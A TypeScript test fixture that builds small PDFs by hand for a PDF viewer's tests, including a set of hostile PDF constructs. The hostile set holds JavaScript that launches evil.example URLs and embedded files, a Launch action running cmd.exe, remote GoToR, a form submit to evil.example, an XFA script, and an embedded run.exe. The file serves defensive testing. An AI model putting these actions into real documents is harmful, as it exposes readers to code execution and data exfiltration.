// Small PDFs written by hand, so a test reads what is in the file. Only for the tests of the PDF
// viewer: the picture formats, the locked file, the Bangla one and four files of the security review
// of the upload check are real files beside this one (fixtures/pdf).

export type PdfParts = {
    /** One content stream per page. The default page has a black box at 100, 500 (400 x 200) of 600 x 800. */
    pages?: string[];
    /** Extra entries of the catalog, of every page and of every page's resources. */
    catalog?: string;
    page?: string;
    resources?: string;
    /** Objects numbered from 10 on, for the entries above to point at. */
    objects?: string[];
    mediaBox?: string;
    /** What /Count says; default the truth. */
    count?: number;
};

export const BLACK_BOX = '0 g 100 500 400 200 re f';

/** A stream object with its true length. */
export function streamObject(content: string, entries = ''): string {
    return `<< ${entries} /Length ${content.length} >>\nstream\n${content}\nendstream`;
}

/** Every character is one byte (Latin-1). */
export function buildPdf({
    pages = [BLACK_BOX],
    catalog = '',
    page = '',
    resources = '',
    objects = [],
    mediaBox = '[0 0 600 800]',
    count,
}: PdfParts = {}): Uint8Array<ArrayBuffer> {
    const table = new Map<number, string>();
    const firstPage = 10 + objects.length;
    const kids = pages.map((_, index) => `${firstPage + index * 2} 0 R`);

    table.set(1, `<< /Type /Catalog /Pages 2 0 R ${catalog} >>`);
    table.set(
        2,
        `<< /Type /Pages /Kids [${kids.join(' ')}] /Count ${count ?? pages.length} >>`,
    );
    objects.forEach((object, index) => table.set(10 + index, object));
    pages.forEach((content, index) => {
        const number = firstPage + index * 2;

        table.set(
            number,
            `<< /Type /Page /Parent 2 0 R /MediaBox ${mediaBox} /Contents ${number + 1} 0 R /Resources << /Font << /F 3 0 R >> ${resources} >> ${page} >>`,
        );
        table.set(number + 1, streamObject(content));
    });
    // A font that is not in the file: every reader brings its own Helvetica.
    table.set(3, '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>');

    let text = '%PDF-1.7\n';
    const offsets = new Map<number, number>();

    for (const [number, body] of [...table].sort(([a], [b]) => a - b)) {
        offsets.set(number, text.length);
        text += `${number} 0 obj\n${body}\nendobj\n`;
    }

    const size = Math.max(...table.keys()) + 1;
    const start = text.length;
    text += `xref\n0 ${size}\n0000000000 65535 f \n`;

    for (let number = 1; number < size; number++) {
        const offset = offsets.get(number);
        text +=
            offset === undefined
                ? '0000000000 65535 f \n'
                : `${String(offset).padStart(10, '0')} 00000 n \n`;
    }

    text += `trailer\n<< /Size ${size} /Root 1 0 R >>\nstartxref\n${start}\n%%EOF\n`;

    return Uint8Array.from(text, (char) => char.charCodeAt(0));
}

const SCRIPT = `<< /S /JavaScript /JS (app.launchURL\\('https://evil.example/js'\\); this.exportDataObject\\({cName: 'x', nLaunch: 2}\\);) >>`;
const URI = '<< /S /URI /URI (https://evil.example/link) >>';

/** Each kind of thing a PDF can try, on a page with the black box. Every one must still draw. */
export const HOSTILE: Record<string, PdfParts> = {
    'a script when the file opens': { catalog: `/OpenAction ${SCRIPT}` },
    'a named script tree': {
        catalog: `/Names << /JavaScript << /Names [(a) ${SCRIPT}] >> >>`,
    },
    'scripts on every event of the file and the page': {
        catalog: `/AA << /WC ${SCRIPT} /DP ${SCRIPT} >>`,
        page: `/AA << /O ${SCRIPT} /C ${SCRIPT} >>`,
    },
    'an address opened with the file': { catalog: `/OpenAction ${URI}` },
    'a program started with the file': {
        catalog:
            '/OpenAction << /S /Launch /F (cmd.exe) /Win << /F (cmd.exe) /P (/c calc) >> >>',
    },
    'a file on another server opened with this one': {
        catalog:
            '/OpenAction << /S /GoToR /F << /FS /URL /F (https://evil.example/x.pdf) >> /D [0 /Fit] >>',
    },
    'a link over the whole page': {
        page: `/Annots [<< /Type /Annot /Subtype /Link /Rect [0 0 600 800] /Border [0 0 0] /A ${URI} >>]`,
    },
    'a form that sends itself': {
        catalog:
            '/AcroForm << /Fields [10 0 R] /NeedAppearances true /DA (/F 12 Tf 0 g) >>',
        page: '/Annots [10 0 R]',
        objects: [
            `<< /Type /Annot /Subtype /Widget /FT /Btn /Ff 65536 /T (send) /Rect [10 10 90 40] /A << /S /SubmitForm /F << /FS /URL /F (https://evil.example/form) >> >> /AA << /PV ${SCRIPT} >> >>`,
        ],
    },
    'an XFA form with a script': {
        catalog: '/AcroForm << /Fields [] /XFA 10 0 R >> /NeedsRendering true',
        objects: [
            streamObject(
                '<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/"><template xmlns="http://www.xfa.org/schema/xfa-template/3.3/"><subform name="f"><event activity="initialize"><script contentType="application/x-javascript">xfa.host.gotoURL("https://evil.example/xfa")</script></event></subform></template></xdp:xdp>',
            ),
        ],
    },
    'a file inside the file': {
        catalog:
            '/Names << /EmbeddedFiles << /Names [(run.exe) 10 0 R] >> >> /AF [10 0 R]',
        page: '/Annots [<< /Type /Annot /Subtype /FileAttachment /Rect [10 10 40 40] /FS 10 0 R >>]',
        objects: [
            '<< /Type /Filespec /F (run.exe) /EF << /F 11 0 R >> >>',
            streamObject('MZ', '/Type /EmbeddedFile'),
        ],
    },
    'a film with a player': {
        page: '/Annots [<< /Type /Annot /Subtype /Screen /Rect [10 10 90 90] /A << /S /Rendition /OP 0 /R << /S /MR /C << /S /MCD /CT (video/mp4) /D << /FS /URL /F (https://evil.example/film.mp4) >> >> >> >> >>]',
    },
};
